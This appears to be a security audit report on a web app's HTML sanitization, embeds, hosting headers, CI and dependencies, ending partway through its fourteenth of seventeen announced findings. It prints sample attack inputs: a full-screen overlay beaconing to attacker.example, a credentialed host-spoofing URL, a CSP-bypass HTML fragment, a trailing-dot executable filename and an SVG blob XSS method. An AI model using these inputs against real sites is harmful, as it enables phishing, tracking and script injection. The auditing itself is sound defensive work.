# Phase 1B-1 Audit Report — Track T3A: Security, Sanitization, Embeds, Hosting & Supply Chain

> **Auditor:** `@t3a-security` (Track T3A)
> **Branch:** `audit-hardening` (`main` @ `0cee11b`, `v2.12.0.a`)
> **Primary Owned Paths:** `src/lib/{htmlSanitize,materialValidation,viewer*,embedResolver,mathRender,syntaxHighlight}.ts`, `src/components/RichMathText.*`, `src/components/viewer/*.{ts,tsx}`, `src/components/viewer/{web,markdown,code,shared}/*`, `index.html`, `vite.config.ts`, `public/404.html`, `.github/workflows/*`
> **Finding Count:** **17** (`2` S0 Critical · `9` S1 High · `4` S2 Medium · `2` S3 Low — `16` `FIX-NOW`, `1` `LEAVE-ALONE`; hard cap ≤ 25)

---

## Executive Summary

Trillis demonstrates thoughtful local-first security fundamentals—KaTeX runs with `trust: false` and bounded `maxSize`/`maxExpand`, `syntaxHighlight.ts` emits React text nodes with sticky linear-time tokenizers, `.xml` renders as inert plain text, and prototype-pollution guards (`isReservedPrototypeKey`, `Object.hasOwn`, `Map`) are applied across dynamic record boundaries.

However, adversarial inspection and empirical headless-Chromium verification uncovered **2 `S0 Critical` vulnerabilities** and **9 `S1 High` security, hosting, and supply-chain gaps** that must be remediated before `ui-rebuild` and Goal 5/6 cloud sync & Cloudflare Pages launch:
1. **Same-origin `blob:` XSS vectors (`T3A-01`, `T3A-05`):** Stored `.svg` previews attach a same-origin `blob:` (`image/svg+xml`) URL to `<img>`, executing arbitrary JavaScript with full `localStorage`/`IndexedDB` access when opened in a new tab via context menu or drag; `useStoredFileLoader` also trusts non-empty `record.blob.type` without re-wrapping to `classified.effectiveMime`, and `ImageLightboxModal` + `ViewerErrorCard` leaks raw `blob:` `"Open in new tab"` links on broken stored images.
2. **Regex CSP injection bypass in `buildSandboxedHtmlSrcDoc` (`T3A-02`):** Any `<head>` substring inside an HTML attribute (`<html a='<head>'>`), `<title>`, or `<style>` swallows the injected `<meta http-equiv="Content-Security-Policy">` tag, completely disabling `default-src 'none'` inside `<iframe sandbox="" srcDoc>` and allowing outbound beacons, external stylesheets, and in-frame phishing navigation.
3. **Host-DOM HTML sanitization & post-DOMPurify string-replacement gaps (`T3A-03`) + unsandboxed third-party embed iframes (`T3A-04`) + one-way MIME/extension/URL spoofing (`T3A-06`).**
4. **Hosting, CSP, CI & supply-chain gaps (`T3A-07`–`T3A-10`):** Production `zod@^3.25.0` carries `GHSA-mrhx-c7xc-m3w5` (`HIGH`), `public/_headers` and `public/_redirects` do not exist yet (and `pdfjs-dist` lacks `isEvalSupported: false` for strict CSP), `public/404.html` + `index.html` break on `/` builds and multi-query routes, and `deploy.yml` publishes to production without running `typecheck`, `lint`, unit `test`, or E2E suites.

---

## Findings

### [T3A-01] Stored SVG previews and un-rewrapped `Blob.type` values expose same-origin `blob:` XSS on new-tab open
- **Severity:** S0
- **Disposition:** FIX-NOW
- **Effort / Radius:** S — Isolated
- **Location:** `src/components/viewer/useStoredFileLoader.ts:L69-L72`, `src/components/viewer/useStoredFileLoader.ts:L106-L139`, `src/components/viewer/image/ImageViewerView.tsx:L49-L50`, `src/components/viewer/image/ImageViewerView.tsx:L431-L436`
- **Category:** Security
- **Evidence & Failure Mode:** For stored `.svg` materials (including untrusted `.svg` attachments imported from a `.course.zip`), `useStoredFileLoader.ts:L113-L117` creates a same-origin `blob:` object URL with `Content-Type: image/svg+xml` and passes it to `<img src={srcUrl}>` in `ImageViewerView.tsx:L433`. Although `<img src="blob:...">` inhibits scripts while embedded, right-clicking the preview and choosing **"Open image in new tab"** (or middle-clicking / dragging to the tab bar) navigates a top-level tab to `blob:<trillis-origin>/<uuid>` (`image/svg+xml`). Empirical verification in headless Chromium confirmed that `<svg onload="...">` / `<script>` executes in the full Trillis origin and reads `window.localStorage` and `IndexedDB`. In addition, `useStoredFileLoader.ts:L70` classifies using `record.mimeType || fileMime` while ignoring `record.blob.type`, yet `L113-L115` leaves `record.blob` un-rewrapped whenever `record.blob.type` is non-empty and not `'application/octet-stream'`—so a mismatched `record.blob.type` (e.g., `text/html` on a `.png` record, or `image/png` on a `.svg` record) either mints an executable `text/html` same-origin `blob:` URL or breaks valid `.svg` decoding.
- **Why Worth Fixing (or Leaving Alone):** Eliminates a verified same-origin `S0` XSS vector achievable in one context-menu click on an imported course's `.svg` diagram—even more critical once Goal 5 stores OAuth/sync metadata in browser storage. Always re-wrap `blobForUrl` with `new Blob([record.blob], { type: classified.effectiveMime })`, and feed stored `.svg` `<img>` previews a base64 `data:image/svg+xml;base64,...` URI (which browsers isolate in an opaque `null` origin on new-tab navigation) instead of a same-origin `blob:` URL.
- **Cross-Track Pings:** `@t2-persistence` (complements `T2-08` on `openStoredFile.ts` `record.blob.type`), `@t3b-viewers` (`ImageViewerView.tsx:L50, L433` consumes `source.blobUrl`).

### [T3A-02] `buildSandboxedHtmlSrcDoc` regex `<head>` injection is trivially bypassed, disabling the HTML viewer's sandbox CSP
- **Severity:** S0
- **Disposition:** FIX-NOW
- **Effort / Radius:** S — Isolated
- **Location:** `src/lib/htmlSanitize.ts:L103-L119`, `src/components/viewer/web/WebMarkupViewerView.tsx:L58-L61`, `src/components/viewer/web/WebMarkupViewerView.tsx:L180-L186`
- **Category:** Security
- **Evidence & Failure Mode:** `buildSandboxedHtmlSrcDoc` (`src/lib/htmlSanitize.ts:L110-L119`) locates the insertion point for `SANDBOX_CSP_META` (`default-src 'none'; style-src 'unsafe-inline'; img-src data:; font-src data:;`) using `/<!--[\s\S]*?-->|<head(?:\s[^>]*)?>/gi`. Because this regex skips only `<!--...-->` comments and ignores HTML tag attributes, RCDATA (`<title>`, `<textarea>`), and RAWTEXT (`<style>`, `<script>`, `<xmp>`), any stored `.html`/`.htm` file containing `<html data-x='<head>'>`, `<html data-x="<head>">`, `<title><head></title>`, or `<style>/* <head> */</style>` causes `SANDBOX_CSP_META` to be injected *inside* an attribute literal or raw text node, resulting in **zero `<meta http-equiv="Content-Security-Policy">` element in the parsed DOM**. Without that CSP active, `<iframe sandbox="" srcDoc={...}>` still blocks JavaScript, **but allows arbitrary outbound network beacons (`<img src="https://...">`), external stylesheet loads, CSS `@import`/`background-image` tracking, and `<a href="https://...">` in-frame phishing navigation** inside the viewer modal. Conversely, valid HTML5 documents starting with `<!DOCTYPE html><html><body>` (without `<head>`) get `<meta>` prepended *before* `<!DOCTYPE html>` (`L118`), forcing Quirks Mode rendering.
- **Why Worth Fixing (or Leaving Alone):** Directly defeats the offline/zero-network isolation guarantee of `WebMarkupViewerView` with a 15-byte payload (`<html a='<head>'>`) while also fixing Quirks Mode rendering on valid HTML5 files. Parsing via inert `new DOMParser().parseFromString(rawHtml, 'text/html')`, stripping `<base>`, prepending the CSP `<meta>` (including `form-action 'none'; base-uri 'none';`) as `doc.head.firstChild`, and serializing `'<!DOCTYPE html>\n' + doc.documentElement.outerHTML` eliminates 100% of regex/HTML5 parser differentials.
- **Cross-Track Pings:** None

### [T3A-03] `sanitizeViewerHtml` permits full-viewport inline `style` overlays/CSS beacons and DOM clobbering, and `markdownRenderer` mutates HTML strings post-DOMPurify
- **Severity:** S1
- **Disposition:** FIX-NOW
- **Effort / Radius:** S — Isolated
- **Location:** `src/lib/htmlSanitize.ts:L8-L39`, `src/lib/htmlSanitize.ts:L42-L101`, `src/components/viewer/markdown/markdownRenderer.ts:L153-L196`, `src/components/viewer/markdown/markdownRenderer.ts:L319-L336`
- **Category:** Security
- **Evidence & Failure Mode:** Three compounding sanitization weaknesses affect `.md` and `.ipynb` HTML fragments rendered directly into the host Trillis DOM via `dangerouslySetInnerHTML` (`MarkdownViewerView.tsx:L344`, `NotebookViewerView.tsx:L146, L584`):
  1. **Unrestricted inline `style="..."` (`htmlSanitize.ts:L26-L35`):** `<style>` tags are forbidden, but inline `style` attributes are allowed untouched. Any untrusted `.md` or `.ipynb` output can render `<div style="position:fixed;inset:0;z-index:999999;background:url(https://attacker.example/track)">` to overlay a full-screen phishing/clickjacking surface over the entire Trillis app and fire CSS `url(...)` tracking requests without `no-referrer`.
  2. **DOM clobbering & unguarded URI attributes (`htmlSanitize.ts:L45-L74, L95-L100`):** `DOMPurify.sanitize` leaves `SANITIZE_NAMED_PROPS` off (`false` by default, allowing `id`/`name` clobbering of `document`/`window` properties), and `afterSanitizeAttributes` ignores `<area href target="_blank">`, `<video poster="...">`, and `<video>`/`<audio>`/`<track>` tags.
  3. **Post-DOMPurify string substitution (`markdownRenderer.ts:L153-L196, L320-L336`):** `protectMathOutsideCode` extracts `$...$` across raw Markdown *before* `marked` parses links, images, and raw HTML tags, and then `.split(item.placeholder).join(mathHtml)` injects raw KaTeX HTML (`<span class="katex">...`) *after* `DOMPurify.sanitize()` finishes. Whenever two `$` characters appear inside a link URL (`[API](https://host/odata?$filter=a&$select=b)`), link title (`[x](https://example.com "$x$")`), image `alt`, or HTML attribute (`<div title="$x$">`), post-DOMPurify replacement injects unescaped double quotes and `>` inside the attribute—corrupting the rendered DOM in all browsers (and risking attribute-breakout XSS on any serializer that does not escape `<` inside attributes).
- **Why Worth Fixing (or Leaving Alone):** Host-DOM injection of untrusted course Markdown and Jupyter outputs must never escape its container or mutate HTML strings after `DOMPurify`. Tokenize math via a `marked` extension (or replace placeholders only inside parsed DOM `Text` nodes), enable `SANITIZE_NAMED_PROPS: true`, forbid `<video>`/`<audio>`/`<area>` or scrub `poster`/`href`, and strip or strictly allowlist inline `style` properties (blocking `position: fixed`, `url(...)`, `image-set(...)`).
- **Cross-Track Pings:** `@t3b-viewers` (aligns with `T3B-02` / `T3B-04` on sharing a hardened CSS/URI sanitizer across Markdown, Notebook, EPUB, and DOCX).

### [T3A-04] External embed `<iframe>` in `ViewerEmbedContent` lacks `sandbox`, exposing top-navigation hijack, modals, and drive-by downloads
- **Severity:** S1
- **Disposition:** FIX-NOW
- **Effort / Radius:** XS — Isolated
- **Location:** `src/components/viewer/ViewerEmbedContent.tsx:L227-L245`, `src/lib/embedResolver.ts:L237-L321`
- **Category:** Security
- **Evidence & Failure Mode:** `docs/CODE_QUALITY.md:L52` specifies that external embeds enforce `sandbox` without `allow-top-navigation`, yet `ViewerEmbedContent.tsx:L227-L245` renders `<iframe src={embedUrl} ... />` with **no `sandbox` attribute**. At the same time, `embedResolver.ts:L282-L321` marks any `*.sharepoint.com` host ending in `/_layouts/15/embed.aspx` or `/_layouts/15/doc.aspx` (and `onedrive.live.com/embed`) as `embeddable: true` and passes `embedUrl: originalUrl` verbatim with unvalidated query parameters. Because any third party can provision a `*.sharepoint.com` tenant, an unsandboxed iframe can trigger top-level navigation (`window.top.location`), blocking `alert()`/`prompt()` dialogs, or automatic drive-by downloads.
- **Why Worth Fixing (or Leaving Alone):** One `sandbox="allow-scripts allow-same-origin allow-forms allow-popups allow-presentation"` attribute on `ViewerEmbedContent.tsx` blocks `allow-top-navigation`, `allow-top-navigation-by-user-activation`, `allow-modals`, `allow-downloads`, and `allow-popups-to-escape-sandbox` without breaking legitimate YouTube, Vimeo, Google Drive/Docs, or OneDrive playback (update `docs/CODE_QUALITY.md:L52` concurrently so docs match the exact sandbox token set).
- **Cross-Track Pings:** None

### [T3A-05] `ImageLightboxModal` and `ViewerErrorCard` expose raw `blob:` `"Open in new tab"` links and unvalidated `externalUrl` anchors
- **Severity:** S1
- **Disposition:** FIX-NOW
- **Effort / Radius:** XS — Isolated
- **Location:** `src/components/viewer/ImageLightboxModal.tsx:L66-L80`, `src/components/viewer/shared/ViewerErrorCard.tsx:L45-L59`, `src/components/viewer/image/ImageViewerView.tsx:L414-L419`
- **Category:** Security
- **Evidence & Failure Mode:** When `QuestionHeaderImage` opens a stored IndexedDB assessment image (`blob:...`) in `ImageLightboxModal`, `ImageLightboxModal.tsx:L66-L78` permits `srcUrl.startsWith('blob:')` and packages it as `ExternalDirectViewerSource` (`{ kind: 'external-direct', url: 'blob:...' }`). If that image fails to decode (`onError`), `ImageViewerView.tsx:L418` sees `source.kind === 'external-direct'` and passes `source.url` (`blob:...`) as `externalUrl` to `ViewerErrorCard`. `ViewerErrorCard.tsx:L45-L59` renders `<a href={externalUrl} target="_blank">` **without** calling `normalizeSafeHttpUrl(externalUrl)`, surfacing a raw `blob:` `"Open in new tab"` anchor on a stored file (violating `docs/DATA_MODEL.md` §2 and `docs/CODE_QUALITY.md` §6, and enabling same-origin `blob:` script execution if the stored blob carries an active MIME type) while leaving `ViewerErrorCard` unprotected against non-HTTP(S) `externalUrl` props.
- **Why Worth Fixing (or Leaving Alone):** Guarding `ViewerErrorCard` with `const safeExternalUrl = normalizeSafeHttpUrl(externalUrl)` (and keeping `blob:` sources out of `external-direct` URL actions in `ImageLightboxModal`) is a 5-line fix with zero regression risk.
- **Cross-Track Pings:** `@t3b-viewers` (`ImageViewerView.tsx:L418` passes `source.url` into `ViewerErrorCard`).

### [T3A-06] One-way active-markup MIME check, Windows trailing-dot extension bypass, and `user@host` URL spoofing in `materialValidation.ts`
- **Severity:** S1
- **Disposition:** FIX-NOW
- **Effort / Radius:** S — Isolated
- **Location:** `src/lib/materialValidation.ts:L5-L30`, `src/lib/materialValidation.ts:L50-L83`, `src/lib/materialValidation.ts:L255-L259`, `src/lib/materialValidation.ts:L292-L316`, `src/lib/materialValidation.ts:L355-L369`
- **Category:** Security
- **Evidence & Failure Mode:**
  1. **Missing `extension -> MIME` check (`L308-L316`):** `validateMaterialFile` rejects `ACTIVE_MARKUP_MIME_TYPES` (`text/html`, `image/svg+xml`, `text/xml`, `application/xml`) when paired with a mismatched extension, **but never checks `ACTIVE_MARKUP_EXTENSIONS.has(ext)` in reverse**. Uploading or importing `payload.html` or `probe.svg` declared as `type: "image/png"` passes with `{ ok: true }`.
  2. **Windows trailing-dot/space & `.xht` filter bypass (`L5-L30`, `L255-L259`):** `extractExtension("malware.exe.")` slices from the trailing period and returns `"."`, bypassing `DANGEROUS_EXTENSIONS_SET` (`L293`). When downloaded on Windows, Win32/NTFS strips trailing dots and spaces, saving an executable `malware.exe` to disk. Additionally, `.xht` (`application/xhtml+xml`, identical in browser execution to blocked `.xhtml`) is absent from `DANGEROUS_EXTENSIONS` and `BLOCKED_INLINE_EXTENSIONS`.
  3. **Credentialed `user@host` URL spoofing (`L355-L369`):** `isSafeHttpUrl` accepts `https://ocw.mit.edu@attacker.example/slides.pdf` (`parsed.username = "ocw.mit.edu"`), causing truncated URL previews in `MaterialList` to display the spoofed university host while `resolveEmbedUrl` auto-opens `.pdf`/`.mp4`/`.png` paths without `"Leaving Trillis?"`.
- **Why Worth Fixing (or Leaving Alone):** `materialValidation.ts` is the single security chokepoint for every local upload, `.course.zip` attachment import, and external URL check. Enforcing bidirectional active-markup extension↔MIME matching, normalizing trailing dots/spaces + blocking `.xht`, and rejecting URLs with `parsed.username || parsed.password` hardens every caller simultaneously.
- **Cross-Track Pings:** `@t1-domain` (`src/types/course.ts:L67-L73, L215-L221` should reuse `isSafeHttpUrl` instead of separate `z.string().url()` + regex checks so credentialed URLs are rejected at schema parse time too).

### [T3A-07] Supply-chain vulnerabilities: production `zod <4.6.6` memory-exhaustion DoS (`GHSA-mrhx-c7xc-m3w5`) and critical `vitest`/`tinypool`/`cross-spawn` advisories
- **Severity:** S1
- **Disposition:** FIX-NOW
- **Effort / Radius:** M — Cross-Cutting
- **Location:** `package.json:L27`, `package.json:L51`, `src/components/viewer/markdown/notebookTypes.ts:L44-L94`
- **Category:** Hosting-CI
- **Evidence & Failure Mode:** `npm audit --json` identifies **6 vulnerabilities (3 Critical, 1 High, 1 Moderate, 1 Low)**:
  - **Production runtime (`HIGH`, CVSS 7.5):** `zod@^3.25.0` (`<4.6.6`, `GHSA-mrhx-c7xc-m3w5`, `CWE-770`: *Zod can exhaust memory while validating oversized constrained collections*). Trillis runs Zod directly on untrusted user imports up to `50 MB` (`.course.json`, `.course.zip`, `.assessment.json`, progress backups) and `25 MB` `.ipynb` files (`NotebookDocumentSchema` in `notebookTypes.ts:L44-L94`, which also leaves `cells`, `outputs`, and `.passthrough()` objects without upper `.max()` bounds).
  - **Dev & CI toolchain (`CRITICAL`):** `vitest@^3.1.4` depends on vulnerable `tinypool <=2.1.1` (`GHSA-5gmw-xhrv-c9v3`, `GHSA-85c8-ppgw-ccpr` prototype-pollution RCE) and `@vitest/mocker <4.1.12` (`GHSA-82fw-gwwq-j7x9`, `GHSA-qxg6-89mg-rqv8`), alongside `cross-spawn 7.0.0–7.1.0` (`GHSA-ghv9-86vm-4v8m`, `GHSA-w3gc-668g-rf8f`) and `minimatch 11.0.6–11.0.9` (`GHSA-3924-r96c-gp9w`).
- **Why Worth Fixing (or Leaving Alone):** Because `CHARTER.md` §1.4 authorizes a clean-break v3 schema before `ui-rebuild`, upgrading `zod` to `^4.6.7` alongside the v3 schema rewrite (plus adding reasonable `.max()` collection caps in `notebookTypes.ts` and updating `vitest`/`cross-spawn`/`minimatch`) closes the production CVE in one pass instead of migrating Zod twice.
- **Cross-Track Pings:** `@t1-domain` and `@t6-hygiene` (coordinate `zod@^4.6.7` migration across `src/types/course.ts`, `src/lib/storage/types.ts`, and `notebookTypes.ts`, and `vitest` upgrade across unit/E2E configs).

### [T3A-08] Missing `public/_headers` (CSP & security headers), missing `public/_redirects`, and `pdfjs-dist` `isEvalSupported` incompatibility block Goal 6 Cloudflare Pages hardening
- **Severity:** S1
- **Disposition:** FIX-NOW
- **Effort / Radius:** M — Cross-Cutting
- **Location:** `index.html:L8-L40`, `vite.config.ts:L6-L28`, `src/components/viewer/pdf/usePdfDocument.ts:L245-L256`
- **Category:** Hosting-CI
- **Evidence & Failure Mode:** `public/` contains neither `_headers` nor `_redirects` for Goal 6 Cloudflare Pages production hosting:
  1. **No HTTP security headers or document `Referrer-Policy`:** The app ships without `Content-Security-Policy`, `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, `X-Frame-Options: DENY` (`frame-ancestors 'none'`), or `Permissions-Policy`. Without a document-level `Referrer-Policy`, `<video>`, `<audio>`, `pdfjs-dist` `fetch()`, and CSS `url(...)` requests can leak full route/query URLs to external hosts.
  2. **Two concrete CSP incompatibilities in current code:** (a) `index.html:L8-L39` embeds two inline `<script>` blocks (GitHub Pages `/?/` query decoder and pre-paint `.dark` FOUC guard) that will be blocked under `script-src 'self'` unless SHA-256 hashed in `_headers` (or externalized for non-FOUC logic); (b) `usePdfDocument.ts:L245-L256` calls `pdfjs-dist` `getDocument(...)` without `isEvalSupported: false`, causing `pdfjs-dist` to use `new Function(...)` for PostScript/color-space functions and fail under any CSP that omits `'unsafe-eval'`.
  3. **Cloudflare `_redirects` 200-fallback hazard:** A blanket `/* /index.html 200` rule without excluding `/api/*` (Pages Functions OAuth endpoints) and static asset prefixes (`/assets/*`, `/sample-courses/*`, `/screenshots/*`) causes missing binary files to return HTTP `200 text/html`.
- **Why Worth Fixing (or Leaving Alone):** Directly implements Goal 6 (`CHARTER.md` §2) at \$0 recurring cost while giving strong defense-in-depth (`default-src 'self'`, `script-src 'self' '<sha256-fouc>'`, `worker-src 'self' blob:`, `style-src 'self' 'unsafe-inline'`, `img-src 'self' blob: data: https:`, `media-src 'self' blob: https:`, `font-src 'self' blob: data:`, `connect-src 'self' https:`, `frame-src https://www.youtube-nocookie.com https://player.vimeo.com https://drive.google.com https://docs.google.com https://onedrive.live.com https://*.sharepoint.com https://accounts.google.com`, `object-src 'none'`, `base-uri 'self'`, `frame-ancestors 'none'`).
- **Cross-Track Pings:** `@t3b-viewers` (set `isEvalSupported: false` in `src/components/viewer/pdf/usePdfDocument.ts:L245-L256`), `@t2-persistence` (align `_headers` `connect-src`/`frame-src` and `_redirects` `/api/*` exclusions with `T2-11` Cloudflare OAuth & `T2-15` `fetchBundledSampleFile`).

### [T3A-09] `public/404.html` hardcodes `keep = 1` and `index.html` SPA redirect decoder corrupts multi-param queries and slashless base paths across `/` vs. `/Trillis/` builds
- **Severity:** S1
- **Disposition:** FIX-NOW
- **Effort / Radius:** S — Cross-Cutting
- **Location:** `public/404.html:L3-L10`, `index.html:L8-L24`, `vite.config.ts:L7`
- **Category:** Hosting-CI
- **Evidence & Failure Mode:** While `vite.config.ts:L7` reads `process.env.VITE_BASE_PATH ?? '/Trillis/'` and `src/main.tsx:L16` derives `<BrowserRouter basename>` dynamically from `import.meta.env.BASE_URL`:
  1. `public/404.html:L5` hardcodes `keep = 1` (`pathSegmentsToKeep = 1` for `/Trillis/`) and is copied untouched by Vite into `dist/404.html`, breaking 404 deep-link redirects whenever `VITE_BASE_PATH=/` (`keep = 0`) is served without Cloudflare `_redirects` intercepting first (e.g., `vite preview` or non-Cloudflare static hosts).
  2. `index.html:L9-L23` has three URL-decoding bugs when `l.search[1] === '/'`: (a) `.split('&').map(...).join('?')` turns **every** raw `&` into `?` instead of only the first `&` (corrupting `/?/course/cs101&lesson=a&tab=notes` into `/course/cs101?lesson=a?tab=notes`); (b) `l.pathname.slice(0, -1)` unconditionally deletes the final character of `l.pathname` even when there is no trailing slash (corrupting `/Trillis?/course/cs101` into `/Trilli/course/cs101`, breaking `<BrowserRouter basename="/Trillis">`); and (c) `.replace(/^\/+/, '/')` fails to normalize leading backslashes (`/?/\...`).
- **Why Worth Fixing (or Leaving Alone):** Dual-target hosting (`/` on Cloudflare Pages + `/Trillis/` on GitHub Pages) is a locked Phase 3 deliverable (`CHARTER.md` §2, Goal 6). Generating `404.html` `keep` from `VITE_BASE_PATH` in a tiny Vite plugin (or deriving segment count cleanly) and replacing only the first `&` + using `l.pathname.replace(/\/$/, '')` in `index.html` makes deep links deterministic on both hosts.
- **Cross-Track Pings:** None

### [T3A-10] `deploy.yml` publishes directly to production without `typecheck`, `lint`, unit `test`, E2E, or dual-base-path verification, and no PR workflow exists
- **Severity:** S1
- **Disposition:** FIX-NOW
- **Effort / Radius:** S — Cross-Cutting
- **Location:** `.github/workflows/deploy.yml:L1-L55`, `package.json:L6-L14`, `vite.config.ts:L29-L35`
- **Category:** Hosting-CI
- **Evidence & Failure Mode:** `.github/workflows/deploy.yml` runs exclusively on `push` to `main` (`L3-L6`) and executes only `npm ci` followed by `npm run build` (`L30-L35`). There is **zero `pull_request` CI workflow**, and `deploy.yml` never runs `npm run lint`, `npm run test`, `npx vitest run --config tests/e2e/vitest.config.ts`, `npm audit --omit=dev --audit-level=high`, or a dual-base-path build check (`VITE_BASE_PATH=/` and `VITE_BASE_PATH=/Trillis/`). As a direct consequence, `main` currently builds and deploys while **3 unit test files (7 tests) and all 7 E2E suites (26 tests, including 8 security/embed assertions in `tests/e2e/materialsAndSecurity.e2e.tsx`) are broken** (`00-baseline-metrics.md` §2–§3).
- **Why Worth Fixing (or Leaving Alone):** Unchecked deploys allowed 33 broken tests—including security suite drift—to accumulate silently on `main`. Adding a fast `.github/workflows/ci.yml` on `pull_request` + gating `deploy.yml` on `typecheck`, `lint`, `test`, `test:e2e`, and dual `VITE_BASE_PATH` builds prevents regressions across all Phase 3 waves and `ui-rebuild`.
- **Cross-Track Pings:** `@t6-hygiene` (restore green baseline unit + E2E tests and add `"test:e2e"` + E2E `tsconfig` coverage before turning on blocking CI gates).

### [T3A-11] `NotebookViewerView` bypasses `useStoredFileLoader`'s 2 MB text guard up to 25 MB and mounts unbounded cells, outputs, and syntax tokens synchronously
- **Severity:** S1
- **Disposition:** FIX-NOW
- **Effort / Radius:** S — Isolated
- **Location:** `src/components/viewer/useStoredFileLoader.ts:L19-L24`, `src/components/viewer/useStoredFileLoader.ts:L91-L104`, `src/components/viewer/markdown/NotebookViewerView.tsx:L289-L309`, `src/components/viewer/markdown/NotebookViewerView.tsx:L332-L356`, `src/components/viewer/markdown/NotebookViewerView.tsx:L567-L625`
- **Category:** Performance
- **Evidence & Failure Mode:** `useStoredFileLoader.ts:L19-L24` includes `'notebook'` in `TEXT_READ_CATEGORIES`, enforcing `MAX_TEXT_PREVIEW_BYTES` (`2 MB`) at `L98` and setting `textTooLarge = true`. However, `NotebookViewerView.tsx:L289-L304` ignores `storedSource.textTooLarge` and re-reads any `.ipynb` up to `MAX_ARCHIVE_COMPRESSED_BYTES` (`25 MB`) into memory via `readBlobAsText`, runs `JSON.parse` + Zod validation synchronously, and in `Preview` mode (`L567-L625`) renders **every** cell, **every** output block, and **every** syntax-highlighted code/ANSI line into the DOM at once without cell count, output count, or per-cell line caps (whereas `Source` mode truncates at `10,000` lines, `L363`). Opening a `10–25 MB` log-heavy `.ipynb` can create hundreds of thousands of DOM nodes and freeze or crash the tab. Separately, `matchingCellIndices` (`L332-L356`) searches `cell.source`, `stream` `out.text`, and `error` `out.traceback` while completely ignoring `display_data` and `execute_result` outputs (`text/plain` / `text/html`).
- **Why Worth Fixing (or Leaving Alone):** Real data-science `.ipynb` files routinely exceed `2 MB` due to base64 PNG plots (so a higher byte cap than `2 MB` is reasonable), **but** removing `'notebook'` from `useStoredFileLoader`'s redundant check and enforcing bounded cell/output/line caps in `NotebookViewerView` (plus indexing `display_data`/`execute_result` text in search) prevents main-thread DoS while keeping plot-heavy notebooks usable.
- **Cross-Track Pings:** None

### [T3A-12] Suffix-based `direct-*` URL classification in `embedResolver` auto-fetches arbitrary third-party hosts without confirmation and misclassifies HTML wrapper URLs
- **Severity:** S2
- **Disposition:** FIX-NOW
- **Effort / Radius:** S — Isolated
- **Location:** `src/lib/embedResolver.ts:L496-L536`, `src/components/viewer/ViewerEmbedContent.tsx:L270-L331`
- **Category:** Security
- **Evidence & Failure Mode:** `resolveEmbedUrl` (`embedResolver.ts:L496-L536`) classifies **any** `https://` URL whose `pathname` ends with `.pdf`, `.mp4`/`.webm`/`.mov`/`.m4v`, `.mp3`/`.wav`/`.m4a`/`.ogg`, or `.png`/`.jpg`/`.jpeg`/`.webp`/`.gif` as `embeddable: true`. First, clicking such a resource in an imported course bypasses `ConfirmDialog` (`"Leaving Trillis?"`) and immediately fires a `<video>`/`<audio>`/`<img>`/`pdfjs` network request to an arbitrary unconfirmed domain (leaking client IP and, without document-level `Referrer-Policy`, `Referer` headers on `<video>`/`<audio>`/`fetch`). Second, HTML document wrapper pages whose URL paths end in `.pdf` or `.png`—notably `https://github.com/<org>/<repo>/blob/<branch>/notes.pdf` and `https://www.dropbox.com/s/<id>/slides.pdf?dl=0`—are misclassified as raw `direct-pdf` / `direct-image` binaries, causing `PdfViewerView` / `ImageViewerView` to fail on CORS or HTML responses instead of opening cleanly in a new tab.
- **Why Worth Fixing (or Leaving Alone):** Excluding known HTML wrapper routes (`github.com/.../blob/...`, `gitlab.com/.../-/blob/...`, `dropbox.com/...` without `dl=1`/`raw=1`) in `embedResolver.ts` and setting document-level `Referrer-Policy: strict-origin-when-cross-origin` (or `crossOrigin`/`referrerPolicy` where supported) prevents broken PDF previews and referrer leakage with minimal churn.
- **Cross-Track Pings:** None

### [T3A-13] `ViewerEmbedContent` 10s timeout drifts from documented 5s behavior and is suppressed whenever `X-Frame-Options` / CSP error frames fire `onLoad`
- **Severity:** S2
- **Disposition:** FIX-NOW
- **Effort / Radius:** XS — Isolated
- **Location:** `src/components/viewer/ViewerEmbedContent.tsx:L14`, `src/components/viewer/ViewerEmbedContent.tsx:L80-L99`, `src/components/viewer/ViewerEmbedContent.tsx:L121-L124`, `src/components/viewer/ViewerEmbedContent.tsx:L227-L234`
- **Category:** Consistency
- **Evidence & Failure Mode:** `DEFAULT_EMBED_LOAD_TIMEOUT_MS` is `10000` (`10s`, `L14`), contradicting `docs/DATA_MODEL.md:L49` and `docs/COMPONENTS.md:L87` (`5s timeout`). More importantly, `IframeEmbedStage` relies on `iframeEl.addEventListener('error', ...)` (`L80-L89`) or `!loaded && timedOut` (`L122`) to offer fallback guidance. In modern browsers, cross-origin embeds blocked by `X-Frame-Options`, `Content-Security-Policy: frame-ancestors`, or SSO redirects (`accounts.google.com`, `login.microsoftonline.com`) **never fire `error` and fire `onLoad` within milliseconds** for the browser's internal blocked-frame error page—setting `loaded = true` (`L233`) and hiding the timeout banner permanently. For restricted Google Drive/Docs or authkey-bearing OneDrive links (`knownProblematicReason === null`), no helper bar renders inside the stage either.
- **Why Worth Fixing (or Leaving Alone):** Aligning `DEFAULT_EMBED_LOAD_TIMEOUT_MS` with the documented `5000` ms and showing a subtle persistent `"Trouble viewing? Open in new tab"` helper on cloud document iframes (`google-drive` / `onedrive`, which frequently hit sign-in / framing walls) gives users an immediate escape hatch when browsers silently fire `onLoad` on blocked frames.
- **Cross-Track Pings:** None

### [T3A-14] Missing `dir="ltr"` bidi isolation on KaTeX math (`RichMathText`, `markdownRenderer`) and code lines (`CodeTextViewerView`) breaks expressions in RTL/Arabic contexts
- **Severity:** S2
- **Disposition:** FIX-NOW
- **Effort / Radius:** XS — Isolated
- **Location:** `src/components/RichMathText.tsx:L22-L38`, `src/components/RichMathText.css:L13-L31`, `src/components/viewer/markdown/markdownRenderer.ts:L287-L307`, `src/components/viewer/markdown/markdownRenderer.ts:L331-L334`, `src/components/viewer/code/CodeTextViewerView.tsx:L233-L240`
- **Category:** i18n-RTL
- **Evidence & Failure Mode:** `MarkdownViewerView.tsx:L341` and `NotebookViewerView.tsx:L143, L581` render `<article dir="auto">`, and Goal 11 (`CHARTER.md` §2–§3) introduces Arabic (`dir="rtl"`) UI and per-course RTL content. Today, `RichMathText.tsx:L24-L37` and `markdownRenderer.ts:L331-L334` emit `.math-inline`, `.math-display`, and `.katex` nodes without `dir="ltr"` or `unicode-bidi: isolate`, and `CodeTextViewerView.tsx:L234` sets `dir={isPlainText ? 'auto' : undefined}` (omitting `dir="ltr"` on all programming language lines so they inherit ancestor `dir="rtl"`). When embedded inside an Arabic paragraph or RTL page shell, inherited `direction: rtl` reverses operators, minus signs, fractions, and bracket order in LaTeX formulas and source code.
